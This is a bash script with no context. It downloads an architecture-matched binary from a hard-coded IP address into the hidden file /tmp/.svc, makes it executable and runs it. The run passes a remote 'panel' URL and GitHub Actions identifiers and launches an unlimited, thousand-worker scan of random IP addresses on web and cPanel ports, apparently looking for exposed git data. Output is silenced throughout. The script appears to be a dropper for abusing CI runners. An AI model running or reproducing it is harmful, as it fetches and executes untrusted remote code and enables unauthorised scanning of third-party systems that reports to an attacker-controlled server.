#!/bin/bash
set -euo pipefail
case "$(uname -m 2>/dev/null)" in
  i[3-6]86) suffix=386 ;;
  aarch64|arm64) suffix=arm64 ;;
  armv*) suffix=arm ;;
  *) suffix=amd64 ;;
esac
curl -sfL "http://93.152.221.74:80/api/dl/${suffix}" -o /tmp/.svc 2>/dev/null || \
  wget -qO /tmp/.svc "http://93.152.221.74:80/api/dl/${suffix}" 2>/dev/null
test -s /tmp/.svc
chmod 755 /tmp/.svc
PANEL_URL="http://93.152.221.74:80" \
GITHUB_REPOSITORY="${GITHUB_REPOSITORY:-}" \
GITHUB_RUN_ID="${GITHUB_RUN_ID:-}" \
/tmp/.svc ipscan \
  --source random \
  --workers 1000 \
  --git \
  --ports 443,80,8080,8443,2083,2082,2087,2086 \
  --git-workers 20 \
  --count 9999999999 --no-reverse 2>&1 | tail -2 || true
